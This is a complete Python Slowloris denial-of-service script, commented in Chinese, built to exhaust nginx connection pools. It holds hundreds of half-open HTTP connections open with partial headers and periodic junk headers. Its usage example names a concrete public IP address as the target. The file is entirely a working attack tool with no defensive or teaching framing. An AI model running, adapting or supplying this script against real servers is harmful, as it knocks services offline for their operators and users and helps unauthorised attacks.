#!/usr/bin/env python3
"""
Slowloris — HTTP 连接耗尽攻击
原理: 建立TCP连接后只发不完整的HTTP头，吊着nginx连接不放
      开几百个连接就把 nginx worker_connections 占满

用法:
  python3 slowloris.py <target_ip> <port> <connections> [duration]
  python3 slowloris.py 124.223.212.250 80 500 120

不需要 root
"""
import socket
import random
import threading
import time
import sys
import signal

STOP = threading.Event()
stats = {"active": 0, "total": 0}
stats_lock = threading.Lock()

# 常见 User-Agent
UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
]

def slowloris_worker(target_ip: str, target_port: int):
    """建立连接 → 发半截HTTP头 → 吊着不放 → 定期发个假头续命"""
    while not STOP.is_set():
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((target_ip, target_port))
            
            # 发送不完整的 HTTP 请求头
            ua = random.choice(UA_LIST)
            partial = f"GET /{random.randint(0, 999999)} HTTP/1.1\r\nHost: {target_ip}\r\nUser-Agent: {ua}\r\nAccept: text/html,application/xhtml+xml;q=0.9,*/*;q=0.8\r\nAccept-Language: zh-CN,zh;q=0.9,en;q=0.8\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\nCache-Control: no-cache\r\n"
            sock.send(partial.encode())
            # nginx client_header_timeout 默认60s, 我们5s内续命
            
            with stats_lock:
                stats["active"] += 1
                stats["total"] += 1

            # 吊着连接，每隔几秒发一个假头续命
            while not STOP.is_set():
                try:
                    # 随机发一个无用头
                    headers = [
                        f"X-Random-{random.randint(1,9999)}: {random.randint(1,999999)}\r\n",
                        f"Accept-Language: {random.choice(['en-US','zh-CN','ja-JP','ko-KR'])}\r\n",
                        f"Cache-Control: no-cache\r\n",
                    ]
                    sock.send(random.choice(headers).encode())
                    time.sleep(random.uniform(1, 3))
                except Exception:
                    break
        except Exception:
            pass
        finally:
            if sock:
                try: sock.close()
                except: pass
            with stats_lock:
                stats["active"] = max(0, stats["active"] - 1)

signal.signal(signal.SIGINT, lambda *_: STOP.set())
signal.signal(signal.SIGTERM, lambda *_: STOP.set())

def main():
    # 提升文件描述符限制
    import resource as _r
    try:
        _r.setrlimit(_r.RLIMIT_NOFILE, (8192, 8192))
    except: pass
    
    if len(sys.argv) < 4:
        print(__doc__)
        print("用法: python3 slowloris.py <IP> <port> <connections> [duration]")
        sys.exit(1)

    target = sys.argv[1]
    port = int(sys.argv[2])
    conns = min(int(sys.argv[3]), 2000)
    duration = float(sys.argv[4]) if len(sys.argv) > 4 else 120

    try:
        target = socket.gethostbyname(target)
    except:
        pass

    print(f"""
╔══════════════════════════════════════╗
║   🐢 Slowloris 连接耗尽              ║
╠══════════════════════════════════════╣
║  目标: {target}:{port}
║  连接: {conns} (nginx 默认512)
║  时长: {duration}s
║  原理: 半开HTTP连接占满连接池
╚══════════════════════════════════════╝
""")

    for _ in range(conns):
        t = threading.Thread(target=slowloris_worker, args=(target, port), daemon=True)
        t.start()
        time.sleep(0.01)  # 慢慢建立，避免触发你自己的限制

    deadline = time.monotonic() + duration
    while time.monotonic() < deadline and not STOP.is_set():
        time.sleep(2)
        with stats_lock:
            a, t = stats["active"], stats["total"]
            print(f"\r  活跃连接: {a} | 累计: {t} | nginx默认上限: 512", end="", flush=True)
            print(f"\nSLOW: active={a} total={t}", flush=True)

    STOP.set()
    with stats_lock:
        print(f"\n\n  结束 — 累计建立 {stats['total']} 个连接")

if __name__ == "__main__":
    main()
